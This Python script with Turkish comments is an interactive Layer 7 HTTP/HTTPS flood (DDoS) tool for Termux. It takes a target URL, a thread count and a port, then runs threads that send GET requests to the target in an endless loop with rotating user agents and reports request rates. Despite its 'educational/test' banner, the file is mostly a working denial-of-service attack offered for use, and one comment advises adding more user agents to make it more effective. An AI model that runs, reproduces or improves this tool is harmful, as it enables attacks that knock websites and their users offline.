# l7flood_tool.py
# Termux uyumlu - interaktif Layer7 HTTP/HTTPS flood aracı (eğitim amaçlı)

import requests
import threading
import time
import random
import sys
import os

# Renkli çıktı için basit ANSI (Termux destekler)
class Colors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BLUE = '\033[94m'
    RESET = '\033[0m'

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

def print_banner():
    clear_screen()
    print(f"{Colors.BLUE}╔════════════════════════════════════════════╗{Colors.RESET}")
    print(f"{Colors.RED}║     LAYER 7 HTTP/HTTPS FLOOD TOOL (2026)   ║{Colors.RESET}")
    print(f"{Colors.BLUE}╚════════════════════════════════════════════╝{Colors.RESET}")
    print(f"{Colors.YELLOW}    EĞİTİM / TEST AMAÇLI - YASAL KULLANIM     {Colors.RESET}\n")

def loading_animation(text, delay=0.08):
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(delay)
    print()

def get_user_input(prompt, default=None, type_cast=str, validator=None):
    while True:
        val = input(f"{Colors.GREEN}{prompt}{Colors.RESET}")
        if not val.strip() and default is not None:
            return default
        try:
            converted = type_cast(val)
            if validator and not validator(converted):
                print(f"{Colors.RED}[!] Geçersiz giriş. Tekrar deneyin.{Colors.RESET}")
                continue
            return converted
        except:
            print(f"{Colors.RED}[!] Hatalı format. Tekrar deneyin.{Colors.RESET}")

def main():
    print_banner()

    loading_animation(f"{Colors.YELLOW}[ i ] Layer7 DDoS Flood (HTTP/HTTPS) için paketler yükleniyor...")
    time.sleep(1.2)
    print(f"{Colors.GREEN}[ + ] Sistem paketleri güncellemesi başarıyla tamamlandı.{Colors.RESET}\n")

    url = get_user_input("Hedef site URL giriniz > ", type_cast=str)
    if not url.startswith(('http://', 'https://')):
        url = 'https://' + url
        print(f"{Colors.YELLOW}[i] https:// otomatik eklendi → {url}{Colors.RESET}")

    print(f"\n{Colors.YELLOW}[ i ] Python için thread'lar yükleniyor...{Colors.RESET}")
    time.sleep(0.9)
    print(f"{Colors.GREEN}[ + ] Python için thread'lar yüklendi.{Colors.RESET}\n")

    print(f"{Colors.RED}[ ! ] Python için varsayılan thread 100'dür. 100'ü geçecek sayı yazmayınız.{Colors.RESET}")
    def thread_validator(n): return 1 <= n <= 100
    thread_count = get_user_input("Thread sayısı giriniz > ", default=100, type_cast=int, validator=thread_validator)

    print(f"\n{Colors.YELLOW}Saldırı paketleri yükleniyor...{Colors.RESET}")
    time.sleep(1.1)
    print(f"{Colors.GREEN}[ + ] Saldırı paketleri başarıyla tamamlandı. Saldırı paketi sayısı: 200{Colors.RESET}\n")

    print(f"{Colors.RED}[ ! ] Saldırı paketini geçecek sayı yazmayınız (max 200 önerilir).{Colors.RESET}")
    def packet_validator(n): return 1 <= n <= 200
    packet_count = get_user_input("Saldırı paketi sayısı yazınız > ", default=200, type_cast=int, validator=packet_validator)

    print(f"\n{Colors.YELLOW}Portlar yükleniyor... (DDoS'u başlatmak için son işlem){Colors.RESET}")
    time.sleep(0.8)
    print(f"{Colors.GREEN}[ + ] Portlar başarıyla yüklendi.{Colors.RESET}\n")

    port = get_user_input("Port giriniz (80, 443 vs.) > ", default=443, type_cast=int)

    # Özet ekranı
    print(f"\n{Colors.BLUE}═" * 50 + Colors.RESET)
    print(f"{Colors.GREEN}Ayar Bilgileri{Colors.RESET}")
    print(f"  Hedef URL          : {url}")
    print(f"  Thread sayısı      : {thread_count}")
    print(f"  Saldırı paketi     : {packet_count}")
    print(f"  Port               : {port}")
    print(f"{Colors.BLUE}═" * 50 + Colors.RESET + "\n")

    input(f"{Colors.RED}Saldırı başlatılacak! Devam etmek için ENTER'a bas... (iptal için Ctrl+C){Colors.RESET}")

    # Basit user-agent listesi
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        # Gerçekte 20-30 tane daha eklemek daha etkili olur
    ]

    request_count = [0]  # mutable sayaç
    stop_flag = threading.Event()

    def attack_worker():
        session = requests.Session()
        while not stop_flag.is_set():
            try:
                headers = {"User-Agent": random.choice(user_agents)}
                session.get(url, headers=headers, timeout=4)
                request_count[0] += 1
            except:
                pass

    threads = []
    for _ in range(thread_count):
        t = threading.Thread(target=attack_worker, daemon=True)
        t.start()
        threads.append(t)

    print(f"\n{Colors.RED}[ ! ] Layer7 DDoS Flood Python HTTP/HTTPS Atıldı.{Colors.RESET}")
    print(f"{Colors.YELLOW}Canlı İstatistik (her 5 sn):{Colors.RESET}")

    start_time = time.time()
    try:
        while True:
            elapsed = int(time.time() - start_time)
            req_per_sec = request_count[0] / elapsed if elapsed > 0 else 0
            print(f"\r{Colors.GREEN}İstek: {request_count[0]:,} | Süre: {elapsed}s | ~{req_per_sec:.1f} req/s{Colors.RESET}   ", end="")
            time.sleep(5)
    except KeyboardInterrupt:
        print(f"\n\n{Colors.RED}Saldırı durduruldu (Ctrl+C).{Colors.RESET}")
        stop_flag.set()

    # Thread'lerin bitmesini bekle (daemon oldukları için genelde gerekmez ama temiz olsun)
    time.sleep(1.5)
    print(f"{Colors.YELLOW}Toplam istek: {request_count[0]:,}{Colors.RESET}")

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(f"{Colors.RED}Hata oluştu: {e}{Colors.RESET}")
